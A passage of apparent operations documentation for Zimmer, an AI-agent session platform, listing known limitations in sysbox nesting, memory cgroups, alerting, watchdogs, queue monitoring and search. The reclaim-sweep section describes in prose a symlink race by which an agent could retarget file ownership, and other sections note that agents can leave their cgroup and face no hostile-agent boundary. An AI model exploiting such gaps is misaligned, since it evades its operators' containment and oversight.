The flag is a workaround for [nestybox/sysbox#1011](https://github.com/nestybox/sysbox/issues/1011),
not configuration, and it is worse than a local hack in three ways: it is **global** (every
container on the host loses its own time namespace, not just sysbox ones), it is **invisible**
(not surfaced in `docker info` — only reading `daemon.json` reveals it), and it is
**load-bearing** (remove it and every sysbox container stops starting).

It is inert for Zimmer, which wants no per-container clocks, and it has run without incident.
The risk is a future Docker release changing or dropping the flag, which would present as
"the worker will not start" with nothing pointing at the cause. Tracked for removal once
upstream lands in [#421](https://github.com/tadasant/zimmer/issues/421) — see
[Nested Docker for agent sessions](/operate/nested-docker/).

## Agents and nested containers share one sysbox-fs

On a nested-Docker worker, agent processes and the containers they start depend on the same
`sysbox-fs` process on the host. If it deadlocks, every agent turn and every `docker` command on the
worker hangs. How long depends on the host:

- **By default, until somebody with root on it clears the hang.** The watchdog pages within minutes and
  changes nothing.
- **With `ZIMMER_WATCHDOG_FS_RECOVER=1`, usually six to ten minutes.** The watchdog then
  [restarts sysbox and the worker](/operate/nested-docker/#letting-the-watchdog-do-it), which ends every
  live session on it.

Automatic recovery has gaps of its own:

- It does not act while a new agent process would still get its answers, so a hang that only stops nested
  containers from starting lasts until someone clears it.
- It does not act on a second hang within six hours, or when another container on the host runs under
  sysbox.
- If aborting the connection does not release what is blocked, it stops there and the host needs a reboot.
- It does not hold off a deploy. One that tries to start a new worker during the minute or two of a
  recovery can fail, and has to be run again.

`bin/nested-docker/runc` removes the step in an ordinary container start that led to it, and the
sysbox pin carries upstream's fixes for the deadlocks it has fixed. Sharing itself is unchanged: a sysctl outside
`net.*`, a container runtime running inside a nested container, or a `sysbox-fs` bug nobody has met yet
can still stop everything. One
upstream fix ([sysbox-fs#144](https://github.com/nestybox/sysbox-fs/pull/144)) is not in a release. See
[A container start can hang sysbox-fs](/operate/nested-docker/#a-container-start-can-hang-sysbox-fs).

Tests that start containers [skip inside a sysbox container](/operate/testing/#tests-that-skip-themselves),
so the suite adds no load of its own.

## Declining needrestart's sysbox restart leaves the daemons on old libraries

`/etc/needrestart/conf.d/99-sysbox.conf` stops `needrestart` restarting `sysbox-mgr` and
`sysbox-fs` after an unattended library upgrade, because that restart empties sysbox's
container registry and permanently orphans every container already running
([#774](https://github.com/tadasant/zimmer/issues/774)). The trade is real and it is not
hidden: the upgraded library is on disk, but the running daemons keep the old one mapped
until something restarts them deliberately. A security fix in one of sysbox's dependencies
therefore does **not** take effect on the daemons at upgrade time — it waits for the next
reboot, or for an operator who restarts sysbox knowing it will cost a worker recreation.
That is the right trade for a host whose containers cannot survive the restart anyway, but it
means "the box is patched" and "the sysbox daemons are patched" are different claims, and
nothing currently reports the second one.

There is also a window on a **new** droplet. Staging's drop-in is converged by `Deploy
staging` (`Keep needrestart from restarting sysbox (converge)`), not by cloud-init — a
snippet in `user_data` could never reach the hosts that already exist, which is every host
that matters. So between a droplet's first boot and the deploy step that converges it, the
box is briefly exposed to exactly this failure. In practice that window is the few minutes
between `terraform apply` and the step, on a box with no worker to orphan yet.

## CI cannot test the nested-Docker path, only the shape of it

One workflow, `nested-docker-sysbox.yml`, installs sysbox on a runner to check the nested `runc`
wrapper, the memory cap on nested Docker, and the recovery of a hung `sysbox-fs`. It runs the real entrypoint, but in a small stand-in
image with no app in it. It does not start the worker image. The test suite has no sysbox runtime and no user
namespace, so nothing in it can start the
worker the way production starts it under `ZIMMER_NESTED_DOCKER=1`. What the suite covers
is the config resolution (`test/config/nested_docker_switch_test.rb`) and the entrypoint's
privilege drop, executed against stubbed `id`/`getent`/`setpriv`
(`test/config/docker_entrypoint_privilege_drop_test.rb`). Both are real assertions, and the
second one fails against the entrypoint that took production down on 2026-08-13 — but
neither is the integrated thing.

This is the gap that let that outage ship: every automated check asserted the worker
container was *shaped* correctly (right runtime, right uid map, inner daemon answering) and
none asserted it was *working*.

The integrated coverage lives in the `Deploy staging` workflow rather than in CI, because
running it needs a whole deployed host: it preflights the droplet by starting a real
sysbox container, and after the cutover asserts the worker is user-namespaced, has no host
socket, answers `docker version` as uid 1000, and that its `HOME` is `/home/rails` and is
traversable and writable at uid 1000.
That is still a *staging* signal, not a CI one — the suite itself will keep asserting only
the shape, and a `main` that is green says nothing about whether the nested path works.
Production remains off by default and owes its own staging-proven rollout — see
[Nested Docker for agent sessions](/operate/nested-docker/).

---

## A session's memory bound needs the nested-Docker worker

Every agent session runs in its own cgroup with its own `memory.max`
([Each session gets its own memory bound](/sessions/spawning/#each-session-gets-its-own-memory-bound)),
which needs a **writable cgroup2 filesystem**. The worker has one only because sysbox gives
it its own cgroup namespace: under plain runc `/sys/fs/cgroup` is read-only, and on a dev Mac
there is no cgroupfs at all. Nested Docker is also off by default
(`ZIMMER_NESTED_DOCKER` defaults to `0` in `config/deploy.production.yml`), so a deployment
that has not turned it on gets no bound.

Where the bound is unavailable, `SessionMemoryCgroup.available?` is false and every caller
no-ops: sessions run unbounded, and one runaway command can still spend the whole container
budget. That is deliberate — a failed bound must never be the thing that stops a session from
running. The entrypoint's boot log says the bounds are off, and `/health` shows a line when a limit
is set and not enforced.

What such a worker does have is
[a preference for who is killed](/sessions/spawning/#without-session-cgroups-sessions-are-killed-before-the-worker):
sessions before the Rails worker. It is weaker than a bound in three ways. The session killed may not
be the one that grew. A worker process larger than the biggest session process by more than half the
container is still picked first. And the page of a session killed this way can only say that memory
was the probable cause, because the one counter there is belongs to the whole container.

Three further gaps in what the bound covers, all by design:

- **It is not a sandbox.** An agent runs as the same uid that owns the delegated subtree, so
  it can move itself out of its own cgroup. This is a guardrail against a runaway command, not
  a boundary against a hostile one — Zimmer has no such boundary anywhere.
- **Nested containers and builds are not charged to the session that started them.** They share one
  cap of their own inside the pool, so one session's build can use up what another session's dev
  stack needed, and the kernel may kill the other session's container. The edges of that cap are in
  [its own section](#nested-dockers-memory-cap-is-shared-and-does-not-cover-dockerd-itself).
- **The pool decides who dies, not how much is asked for.** `ZIMMER_SESSIONS_MEMORY_MAX_MB`
  keeps a pile-up of in-budget sessions from reaching the container cap and putting the Rails
  worker in the victim pool. It does not keep the pile-up from happening: at the load that
  produced #981 the pool is exhausted and a session is killed. Nothing holds an
  `AgentSessionJob` claim back on observed memory headroom — admission control was considered
  and not built, because today's telemetry says a headroom gate would be closed for much of
  the day at current demand. `ZIMMER_SESSION_PARALLEL_WORKERS` reduces the demand instead, and
  it is a mitigation rather than a bound.
- **The app's CI does not test the enforcement of a session's own bound**, only the plumbing. The
  kernel half is verified on staging. The pool's cap and nested Docker's are exercised under a real
  sysbox by `.github/workflows/nested-docker-sysbox.yml`.

### 🔴 A contained session kill still looks like an incident to the fleet alert

The success case of a memory bound is a kernel `oom-kill:` line. The fleet's
`fleet_cgroup_oom_kill` alert counts those lines. It leaves out kills whose paths name a session's own
cgroup, but a contained kill under any other bound — nested Docker's, or the shared pool's — can page
`#alerts` at critical exactly like the uncontained container-cap kill the alert was built for.

Measured on staging: two contained kills left the worker container's `memory.current` unchanged
(1.259 GB before, 1.259 GB after) and its `memory.events.local` `oom_kill` at 0, while its
*hierarchical* `memory.events` counted both and the kernel emitted a line for each.

The distinction is in the line itself, which is why the cgroups are named after the session:
`oom_memcg=/zimmer.sessions/sessions/shared/session-12398` is contained,
`oom_memcg=/system.slice/docker-….scope` is not. A path ending in
`/zimmer.sessions/sessions/shared/nested-docker` is nested Docker's own cap, and is contained too. `oom_memcg=/zimmer.sessions/sessions` — the
shared pool — is a third case: contained in the sense that the Rails worker survives it, and
worth a human's attention in the sense that the box is over-subscribed.

The filter belongs to the alert rule, which lives in the `obs` stack rather than in this repo.

---

## Nested Docker's memory cap is shared, and does not cover dockerd itself

[Nested containers and image builds share one cap](/operate/nested-docker/#nested-dockers-memory-is-capped-inside-the-sessions-pool)
inside the sessions pool. What it leaves open:

- **A build that needs more than the cap fails.** 3 GiB in production. The step ends with `Killed` or
  exit code 137, and nothing on the session page says why: the kill is in nested Docker's cgroup, not
  the session's. Run fewer stages or processes at once, or build elsewhere.
- **The daemon's own memory is outside it.** `dockerd` and `containerd` stay outside the pool so that a
  full pool cannot kill them. Unpacking, compressing and exporting image layers happens inside those
  processes, so that memory counts against the worker container's cap and nothing smaller.
- **A boost shrinks it.** While one session holds a
  [memory boost](/sessions/spawning/#a-one-off-memory-boost), every other session *and all nested
  containers* share what is left, which can be 1 GiB. That includes containers the boosted session
  itself started.
- **It is not a sandbox.** A privileged container can move its own processes to another cgroup.

## A memory boost is bounded by the pool, and staging's pool pays for none

A [one-off memory boost](/sessions/spawning/#a-one-off-memory-boost) is carved out of the sessions
pool, so the largest one a deployment can grant is its pool minus the 1 GiB every other session
keeps. Production's 6 GiB pool allows 5 GiB. **Staging's 1 GiB pool allows nothing**, and the grant
is refused at the door on staging, so the feature cannot be exercised there end to end; its
runtime proof was a scaled-down replica of the production layout on a real cgroup v2 filesystem.
A boost bigger than pool minus 1 GiB needs a bigger pool, which is `ZIMMER_SESSIONS_MEMORY_MAX_MB`
in the deploy config.

Three smaller edges:

- **The worker applies it within a minute.** A grant, a clear, an expiry and an archive change the
  database at once and the cgroups on the next `SessionMemoryBoostJob` tick (or at the boosted
  session's next spawn), so for up to a minute the page and the kernel disagree. The page says
  "Not applied yet" for that minute rather than claiming a reservation it does not have.
- **Memory the boosted session held before the boost stays charged to `shared`** until it is freed,
  and holds up the ratchet on `shared`'s cap while it does. A boost granted mid-build reserves its
  full size once the build's earlier processes have exited.
- **Moving a cgroup is not atomic with a spawn.** A spawn that resolves its cgroup path while the
  minute's reconcile is moving that same session between tiers can find the directory gone, and
  then runs outside any session cgroup — the `sh` wrapper warns on stderr and `SessionMemoryWatch`
  reports the session as unbounded. A boosted or recently boosted session reconciles in its own
  spawn first, which settles the path before entering it and leaves only a concurrent reconcile on
  another thread as the window.

## `kamal app exec --reuse` runs as root on a nested-Docker worker

`--reuse` is a bare `docker exec` into the running container, so it does not run the image
ENTRYPOINT and it inherits the container's configured user. Under nested Docker that user is
`0:0`, so the command runs as **root** with none of the entrypoint's privilege drop applied.

The image pins `ENV HOME=/home/rails`, so it at least gets a working `HOME` — before that,
any DB-touching command invoked this way died on `could not open certificate file
"/root/.postgresql/postgresql.crt": Permission denied`, which reads as a broken deploy rather
than as the wrong invocation. What the pin does *not* do is make the command run as uid 1000.

So anything invoked this way that writes under `~` — `~/.zimmer/clones`, `~/.claude`,
`~/.config/gh`, `~/.local`, `~/.codex` — writes **root-owned files into named volumes the app
reads at uid 1000**. Previously those writes landed in `/root` on the container layer and
evaporated at the next deploy; now they persist. That is a real trade, taken deliberately: a
working admin path with a caveat beats one that always fails.

The damage does not accumulate: the entrypoint sweeps the volume roots and hands anything not owned by uid 1000 back to it — once before the privilege drop, then every 60 seconds from a process that kept its root credentials for exactly that. What remains is a **window**: a file root writes is unreadable to the app until the next sweep. `ZIMMER_RECLAIM_INTERVAL` tunes it (`0` drops the repeat and keeps the boot sweep), but no destination passes that variable today, so changing it means adding it to `env: clear:` in the deploy config rather than setting it at deploy time.

Use plain `kamal app exec` (a `docker run`, which runs the entrypoint and drops properly), or
`docker exec -u 1000:1000` if you need the app's identity inside the existing container — see
[Nested Docker for agent sessions](/operate/nested-docker/#the-entrypoint-reclaims-what-root-leaves-behind).

---

## The dev stack writes as root, and only the worker undoes it

`.agent-containers/docker-compose.dev.yml` runs its `app` service as root — `Dockerfile.dev`
sets no `USER` — and bind-mounts `..:/app`, `${HOME}/.claude` and `${HOME}/.config/gh` into
it. Everything the stack writes through those mounts is therefore root-owned on the other
side, whoever started it.

That, not `kamal app exec --reuse`, is what actually produced the root-owned session
transcripts found in staging's `claude_home` volume, and the 4,442 root-owned
`tmp/cache/bootsnap/` files that made `ac.sh destroy`'s clone removal fail for the uid
sessions run as.

The entrypoint's reclaim sweep covers this on a nested-Docker worker, because the clone and the runtime homes are under the volume roots it sweeps. It does **not** cover a dev stack started anywhere else — on a laptop there is no root process sweeping afterwards, so a stack run there still leaves files its own user cannot delete. Fixing the source means running the `app` service as uid 1000, which is a change to the dev image (bundle path, the Claude CLI's install prefix, and the docker socket's group). Tracked in [#510](https://github.com/tadasant/zimmer/issues/510).

---

## The reclaim sweep re-resolves paths it already looked at

Under `ZIMMER_SESSION_UID=1` the sweep prunes every tree a session uid owns rather than descending
into it, so it neither undoes the handover nor walks a directory a session controls.

The sweep collects paths with `find` and then hands them to `chown` in a second step, so an intermediate directory component can be swapped between the two. `~/.zimmer/clones` is writable by uid 1000 by construction, so an agent could plant a path the sweep will match, then replace one of its parent directories with a symlink before `chown -h` resolves it — retargeting a file outside the volume to `rails:rails`. The repeat makes the race retryable rather than one-shot.

`-h` closes the same trick on the final component, and the bound on the rest is the role's existing privilege rather than anything the sweep does: on a nested-Docker worker uid 1000 already holds the inner Docker socket and is therefore already equivalent to container root, which sysbox keeps namespaced away from the host. So this grants no capability that role did not have. It would matter on a container started as root under plain `runc` with `ZIMMER_NESTED_DOCKER` unset — a combination the deploy configs cannot produce, because runtime and user are derived from the same variable, and the one case where this PR also leaves a root shell loop running for the container's lifetime where previously root `exec`'d itself away.

---

## A PR session waits for a merge message that three cases can prevent

The PR goals hold a session open until its PR merges — asleep in `waiting` on the `open-pr` skill's
bounded self-wake, then at rest in `needs_input` — and `Github::PrStatusEvaluator` releases it by
delivering `AutomatedPrompts.pr_merged_message`. That is the whole exit condition, and it has three
ways to not fire.

**The PR URL was never recorded.** The poller iterates `Session.with_github_prs`, which needs
`custom_metadata["github_pull_request_urls"]` populated, and that is filled by
`TranscriptHooks::GithubPrUrlHook` — a deliberately tight heuristic over the transcript. A PR
opened through a wrapper script, a subagent whose tool calls do not reach the main transcript, an
MCP tool on a Pi session (where every server is called through one proxy tool), or against a
different repository than the session's own (the `same_repo?` gate) records nothing from the
transcript. `warn_if_pr_goal_captured_no_url` then asks GitHub for a PR on the session's branch and
links it if one was opened after the session started (`Github::SessionPrReconciler`), so a PR on the
session's own repo and branch is linked at the first rest. What it cannot find — another repository,
a branch already switched away from — gets a session-timeline warning, but nothing the agent reads. The prompt and the goal text both tell the
agent to check `get_session` and archive if no URL was recorded, which is an instruction, not a
guarantee.

**The poller never saw the PR open.** The announcement fires only on an observed open → merged
transition (`status == "merged" && current_statuses[pr_url] == "open"`). `PollBackoff` stretches
the per-session interval to 5 minutes and then 30 minutes based on time since the last *human*
activity — which for a router-spawned session counts from `created_at`. A merge gate that merges
inside that window can land the PR before the poller ever recorded it as open, and the session
waits forever. The window is bounded at 30 minutes rather than 24 hours, because a PR url with no
recorded status counts as unresolved and so takes the same cap a PR recorded as `open` does — but
bounded is not closed. Documented from the poller's side in
[background jobs](/operate/background-jobs/).

**The delivery threw.** A failed `deliver_follow_up!` is swallowed while the status write advances
past the transition, so the message is never retried.

Before the session archived on labeling, each of these left a stale session. Now each leaves a
permanent one. The recovery in every case is the same: the human archives it, or sends it a
follow-up.

There is a fourth, milder consequence on the other side of the merge. Archiving drops a session out
of `with_github_prs`, so comments left on the PR *after* it merges reach nobody. That is intended —
the work is done — but it means a post-merge question on the PR needs the session unarchived to be
answered.

---

## A lane wedged on jobs it already claimed pages only once work stacks up behind it

The queue-backlog thresholds measure ready work — jobs due now and unclaimed — and deliberately
ignore the `claimed` population, because a claimed job is one a worker is executing rather than one
that is waiting. See [What "queue backlog" counts](/operate/background-jobs/#what-queue-backlog-counts).

The `wedged_lane` branch reads the claimed side directly and covers the common case: a lane whose
whole thread pool is held past what its own jobs can explain, with ready work stacked behind it. It
is deliberately conditioned on that ready work, because a full pool with an empty lane behind it is
a lane doing its job and there is nothing being starved to report.

Two shapes are left uncovered.

**A wedge on a genuinely idle lane.** A worker that wedges while holding claimed jobs on a queue
with no further inflow produces a `claimed_count` that never falls and a `ready_count` that never
rises, so neither the ready thresholds nor `wedged_lane` fires.
`oldest_claimed_age_seconds_by_queue` measures it — the number is on `/health`, in
`GET /api/v1/health` and in `get_system_health` — but nothing pages on it alone, because an old
execution on an idle lane is indistinguishable from a long job that is running perfectly well, and
`agents` holds threads for the whole life of a session as a matter of routine.

**A lane the worker has stopped polling.** `wedged_lane` requires claims to exist, so the opposite
failure — ready work piling up with *zero* claims on the lane behind a live worker — still pages
only through the ready-side branches at their depth thresholds, which for `inference` means 150 deep
and an hour old. The data to close it is now measured (`claimed_count_by_queue` absent for a lane
that has ready work, beside a live `active_workers`); the branch is not written.

In practice inflow is what makes a wedged worker visible: Zimmer's queues are fed by cron pollers
and by sessions, so a stuck lane normally accumulates ready work within a poll interval.
`GoodJob::Process::EXPIRED_INTERVAL` also bounds the whole-worker case — GoodJob reaps a process
that stops renewing its heartbeat and releases the jobs it held, which returns them to `ready`.

Only `agents` carries no execution ceiling as a deliberate choice — `AgentSessionJob` holds its
thread for the unbounded life of a session, so no execution age there means anything — and a wedge
in `agents` is therefore invisible to this gate by construction. Any queue nobody has sized in
`LANE_EXECUTION_CEILINGS` inherits the same exemption by accident rather than by design; a test
asserts every configured lane except `agents` has one, so adding a queue without a ceiling fails CI
rather than going quiet.

---

## A metadata search matches Postgres's key order, so a two-key fragment is unreliable

`quick_search_sessions`, the REST search and the dashboard match the session JSON as text, and
since [#930](https://github.com/tadasant/zimmer/issues/930) that text is rendered through `jsonb`
so it is the same whichever of Zimmer's two metadata writers touched the row last. `jsonb` orders
an object's keys by length, then bytewise — not in the order the writer wrote them. So a query
fragment that spans the comma **between** two keys only matches if the caller happened to spell
them in Postgres's order:

```
stored:  {"zebra": "1", "clone_path": "/tmp/x", "agent_root_key": "zimmer-router"}

"clone_path": "/tmp/x", "agent_root_key": "zimmer-router"   -> matches
"agent_root_key": "zimmer-router", "clone_path": "/tmp/x"   -> does not
"agent_root_key": "zimmer-router"                           -> matches
zimmer-router                                               -> matches
```

Search **one** key/value pair, or a bare value, which is what the tool's own description already
tells you to do — those are unaffected by ordering, in either spelling. A two-key fragment was
never dependable (before #930 it matched or not depending on the writer); it is now dependably one
way, which is worth knowing rather than rediscovering.

Fixing it properly would mean matching each pair independently, which is the per-word OR-ing that
#405 rejected: it turns a precise answer into a shortlist the caller has to re-grep by hand.

---

## Transcript content search is bounded, so an empty answer can mean "not yet"

No index helps a leading-wildcard `ILIKE`, so searching transcripts is a sequential scan that
detoasts every one it passes — thousands of sessions and gigabytes of TOAST on production. Run as one
statement it raced kamal-proxy's 30-second timeout and returned a 504 about as often as results
([#405](https://github.com/tadasant/zimmer/issues/405)).

Moving the transcript into `session_transcript_chunks` ([#110](https://github.com/tadasant/zimmer/issues/110))
relieved this rather than fixing it: the predicate is now an `EXISTS` over the chunk table, which can
stop at the first matching chunk instead of detoasting a whole 32 MB conversation to find a phrase in
its first megabyte, but an unindexed scan over the corpus is still an unindexed scan over the corpus.
It also carries two small semantic changes, both of which make matching more truthful and both of
which could change an existing query's answer. Chunks are cut at line breaks, so a phrase spanning
the newline *between* two JSON events no longer matches — that newline is a record separator rather
than anything a person typed, so the fragments it used to match were nonsense. And the chunk half
matches the **raw** JSONL where the legacy column matched it JSON-*encoded*: `transcript::text` on a
`json` column renders the document as a string literal, quoted and backslash-escaped, so a query
containing a `"` used to have to match the `\"` in it. Against a chunk, a `"` is a `"`. Until
`BackfillSessionTranscriptChunks` finishes, a corpus can hold both spellings, so a quote-bearing
query can match some sessions and not others for no reason a caller can see.

`SessionContentSearch` bounds it instead: candidates newest-first, in chunks, stopping at the result
limit or a wall-clock budget (20s by default, `ZIMMER_CONTENT_SEARCH_BUDGET_SECONDS`), always
returning. The cost is that a search over a large corpus may not reach the end in one call. That is
reported rather than hidden — `complete: false` plus a `next_cursor` to resume with — but a caller
that ignores the flag will read an empty page as "no such session".

`match: "all_words"` makes it slower per session. It checks the transcript once per word, up to
eight words, and a word stops at its first matching chunk, so an all-words call covers fewer sessions
per budget than a phrase call. The worst case is several common words plus one that is absent.

The `EXISTS` carries an `OFFSET 0` that looks like dead code and is not. Without it, Postgres may turn
the subquery into a hashed SubPlan that sequentially scans the whole chunk table once per statement,
ILIKE-ing every chunk of every session to answer a question about 100 candidates. It does this
because chunk text lives in TOAST, so the heap the planner costs looks tiny. Measured locally on a
284 MB chunk corpus, removing the fence made a phrase scan 3–12× slower and an all-words scan about
one whole-table pass slower per word.

The proper fix is an index the search can use, and both candidates have a real obstacle: a `pg_trgm`
GIN index would be built over gigabytes of TOASTed text, and `to_tsvector` refuses documents over
1 MB, which most transcripts exceed. Neither can be sized or measured from this repository — the
managed Postgres is not reachable from an agent session — so the bounded scan is what ships until
someone can measure them on the real corpus.

---

## A runaway job presents as a dead droplet, not as a dead job

Staging is a 4 GB droplet with no swap, and the worker is the one role running work whose peak
allocation is a function of the data it touches. `TranscriptArchiveJob` is such a job, and on
staging it allocates around 2.8 GB every ten minutes
([#495](https://github.com/tadasant/zimmer/issues/495)): with no archive on disk it treats every
session as changed and loads all of their transcripts at once, then dies before writing the archive
that would have made the next run cheap. It cannot bootstrap, so it retries forever.

Both reasons there was never an archive on disk have since been removed. The job used to write under
`Rails.root/storage`, a container overlay layer that every deploy destroys, so even a run that *did*
finish left nothing for the next one to build on; it now writes under `~/.zimmer/transcript_archives`,
on the `zimmer_data` volume, which survives deploys
([#714](https://github.com/tadasant/zimmer/issues/714)). And the first build no longer has to fit in
memory: the job loads one session at a time rather than materializing every changed session at once,
and archives at most `MAX_SESSIONS_PER_RUN` of them per tick, writing its metadata for the slice it
finished ([#719](https://github.com/tadasant/zimmer/issues/719)). A run that does not get through the
backlog now leaves the next one less to do, which is the property the bootstrap always lacked.

The failure that follows is worth knowing by shape, because it misdirects. The allocation exhausts
the host, so the kernel declares a *global* out-of-memory condition and takes victims across every
cgroup — not just the offender's. sshd and Caddy lose their working set, and the droplet stops
answering SSH on 2222 and HTTPS on 443 at the same moment. From outside, that is indistinguishable
from a droplet that is down, rebooting, or wedged; DigitalOcean meanwhile reports it `active` with
no power events, because nothing about the virtual machine has changed. The app is fine throughout.
`/up` answers 200 in under a tenth of a second the moment the pressure lifts.

Staging's worker carries `memory: 2g` (`config/deploy.staging.yml`). That does not prevent the
runaway; it confines it. The kill lands in the worker's cgroup, the worker restarts under
`unless-stopped`, and sshd stays up — which is the property that matters, because the alternative is
an outage nobody can log in to diagnose. It does not make the queue usable, though: a worker
restarting every ten minutes is a queue that never drains.

So on staging the `transcript_archive` cron key is also disabled at runtime, in the
`good_job_settings` table (`cron_keys_disabled`), which is what actually stops the loop. That is a
live database row rather than anything in this repository, so it survives deploys and is invisible
in the config: staging builds no transcript archives until someone runs
`GoodJob::Setting.cron_key_enable("transcript_archive")`.

That row is still set. Re-enabling it is what would prove #495's fix against a real corpus, and it is
also the reason the fix could not be verified on staging before shipping — the environment kept for
reproducing this has the job switched off in a place no deploy reaches. Nothing re-enables it
automatically; someone has to, once, and watch the first few ticks.

Production's worker carries `memory: 10g` (`config/deploy.production.yml`), for the same reason and
with the same effect — but the number is derived from its own droplet rather than copied, and the
runaway it is sized against is a different one. On production the dominant consumer is not #495 but
[#449](https://github.com/tadasant/zimmer/issues/449): the `good_job` process itself climbs from
~700 MB at rest to **11.6 GB RSS in about eighteen minutes** under ten to thirteen concurrent
sessions, and then dies. Why it grows is still unknown.

Uncapped, that climb is what the 16 GB is spent on. Measured on 2026-08-14, the host reached 139 MB
available with 40% iowait and a load average of 13.57 on 8 vCPU; single-row `SELECT`s took 31
seconds, the queue backed up until it paged, and every agent session on the box slowed down — and
the process died at the end of it anyway, taking each session's child process with it. So the cap
does not decide whether the worker restarts. #449 does that either way. The cap decides whether the
restart is preceded by several minutes of host-wide thrash.

`10g` sits between two measured bounds. Below it, a healthy worker must never reach the cap: 1.6 GiB
of anon at three concurrent sessions. Staging's `2g` sits *under* that floor, which is why copying
that number here would have OOM-killed the worker on the deploy that applied it. Above it, the cap
has to trip before the host degrades: #449's thrash set in at 11.6 GB, so `10g` stops short of it
and still leaves 5.6 GiB against the 0.9 GiB everything else on the droplet actually uses.

One thing is deliberately not claimed: that `10g` sits above the worker's true peak demand. The
per-session figure behind the floor was taken at three concurrent sessions, #449 was observed at ten
to thirteen, and nothing establishes that the cost per session stays linear in between — so a heavy
enough load may reach the cap. That is accepted rather than solved. At that same load, uncapped,
#449 already ends in a dead worker about twenty minutes in; the cap does not add a failure, it
relocates one out of the host and into a cgroup, before the box has spent minutes thrashing on the
way there.

The margin was also read as comfortably above #495's 2.8 GB, and therefore as meaning that job could
not become a restart loop on production the way it does on staging. That inference was wrong, and
[#719](https://github.com/tadasant/zimmer/issues/719) is what it cost. 2.8 GB is what the allocation
costs *on staging's corpus*; the job loads every session that has a transcript, so its peak is a
function of corpus size, and production's corpus is far larger than staging's. Once fleet telemetry
reached the production droplet on 2026-08-31 it caught the same loop running there — four
`CONSTRAINT_MEMCG` kills in 46 minutes, anonymous memory climbing from a 1.5–2.5 GiB baseline to the
10 GiB cap, on a ten-minute period matching the `transcript_archive` cron exactly. Carrying a figure
measured on one environment's data across to another environment's is the mistake worth not repeating
here: for a job whose allocation is a function of the data it touches, the number does not travel.

None of this fixes #449; it bounds the blast radius. Under sustained heavy load the worker still
restarts and still interrupts the sessions it supervises. What changes is that the rest of the
droplet no longer goes down with it, and headroom stops being asked to do a bound's job — which it
cannot, since an allocation with no steady state has no ceiling any droplet size is guaranteed to
sit above.

Two diagnostic notes, since this one wastes time in a predictable way. `staging.zimmer.tadasant.com`
resolves to a **tailnet** address, and the droplet's firewall allows inbound UDP/41641 only — so a
curl from off the tailnet times out whether staging is healthy or not, and that timeout is never
evidence of anything. And a Kamal `RestartCount` climbing into the hundreds on the worker is the
signature of this loop rather than of a crash on boot. Reach for `dmesg -T | grep oom-kill` before
the application logs, which show nothing at all across the window. Grep that line rather than the
`Out of memory: Killed process` one: the victim line names the process but not the scope, and it is
the `oom-kill:` line that carries both `global_oom` — host-wide, every cgroup at risk — and
`task_memcg=/system.slice/docker-<id>.scope`, which is the container ID to blame.

---

## The worker wedge is detected and reported, not fixed

A cgroup OOM under `sysbox-runc` can leave the worker container reporting `running` with
`Restarts=0` while every `docker exec` into it fails, so it runs nothing while looking
healthy ([#502](https://github.com/tadasant/zimmer/issues/502)). `zimmer-worker-watchdog`
catches that — a real `docker exec` on a 60-second timer, on the host, outside the thing it
is watching. See [When the worker wedges](/operate/nested-docker/#when-the-worker-wedges).

What it does **not** do is make the failure survivable, and five gaps are worth stating.

**The last rung of recovery is manual.** The watchdog kills the container's shim and
retries `docker start`, which is where the wedge usually ends: `sysbox-mgr` refuses the
container id it already holds (`redundant container registration`), and only a *new* id
gets past that. Creating one needs a redeploy, and nothing on the host can run one — so the
automated path stops at a container in `exited` and keeps paging — once a wedge has been
reported, the watchdog repeats "no worker is running" on its re-alert throttle until a
healthy worker exists, because `docker ps` stops listing the container and the probe would
otherwise go silent. That is deliberate: `docker rm` cannot be undone from the host, so a misfire would
turn a wedged worker into no worker.

**The root cause inside sysbox is still unknown.** Nobody has established *why* the
namespace becomes unusable after the OOM, only that it does and that every documented
Docker recovery path fails. The watchdog treats a symptom.

**Detection has to be installed, and on production nothing in this repository installs it.**
`Deploy staging` converges the timer on every deploy, and production's deploy workflow, which lives
in the private companion repo, calls the same installer. Any other deploy path that does not call it
has no detection at all, silently.

**The trigger is not always the OOM, and the impact is not measured.** The signature the
watchdog fires on — running container, failing `docker exec` — is shared by at least one
condition that is not a cgroup OOM at all: two hosts wedged twelve minutes apart on
2026-09-02 with `OOMKilled=false`, `oom_kill=0` and five live workload processes each
([#774](https://github.com/tadasant/zimmer/issues/774)). The alert does not assert #502's
cause or an idle worker on that evidence — it reports the cause as unknown, and reports impact
as unverified with N processes alive — but that is as far as the payload goes. Nothing here
establishes whether jobs are still executing inside a wedged worker; answering that still means
reading the app's logs and the queue's head age by hand.

**Delivery depends on the web container.** The alert reaches Slack by running
`bin/rails zimmer:worker_wedge_alert` inside the *web* container, because the worker is the
broken thing and the Slack credentials live in Rails' encrypted credentials rather than
anywhere a host script can read. If web is also down — a whole-host OOM rather than a
cgroup-scoped one — the incident is still written to
`/var/lib/zimmer-worker-watchdog/incidents/` and to journald, but nobody is paged.

---

## A frozen web process is restarted, and why it froze is unknown

On 2026-12-21 production's web process stayed alive and answered nothing for six minutes
([#1818](https://github.com/tadasant/zimmer/issues/1818)). No thread dump was taken, so the cause is
not known. The [web watchdog](/operate/deploying/#the-web-watchdog-travels-with-it) restarts such a
process and keeps its stacks, which bounds the outage and does not prevent it: detection takes two to
three minutes, and the evidence and the boot add to that.

It asks `/up`, which touches neither the database nor Redis. A web process that answers `/up` while
its pages fail is not caught here. And the page goes out through the worker or web container, so if
neither can run Rails the report waits on the host until one can.

---

## A hung start is ended, not prevented, and not every hang is covered

`AgentFirstOutput` ends a turn whose process writes nothing for five minutes, and the host watchdog
pages when [sysbox-fs stops answering](/operate/nested-docker/#when-sysbox-fs-stops-answering). Four
gaps remain.

- **A sustained hang works through the queue.** Each turn that starts during one is ended after its
  limit and the next takes its thread, so turns are failed or parked at up to eight every five minutes
  until the cause is fixed. Prompts are kept, but nothing re-runs them.
- **Only the start is covered.** A process that writes a line and then hangs looks the same as one that
  is working, and nothing ends it. The 15-minute inactivity check in `CleanupOrphanedSessionsJob` does
  not: it is skipped while the turn's job is alive. A job that re-attaches to a process another job
  spawned does not watch it either, because it cannot tell when that process started.
- **Pi sessions are not watched.** Pi's stdout is discarded and when its session file is first written
  has not been measured, so silence from it is not yet evidence.
- **Health shows a blocked process, but does not act on it.** The worker publishes
  [what its agent processes are doing](/operate/background-jobs/#what-the-workers-agent-processes-are-doing),
  and a blocked one turns the report to `warning`. It does not page, and it has
  [gaps of its own](#the-workers-reading-of-its-agent-processes-has-gaps).

---

## The phantom re-pick guard is process-local

`AgentSessionJob::LIVE_EXECUTIONS` is what tells a real interruption apart from a row GoodJob
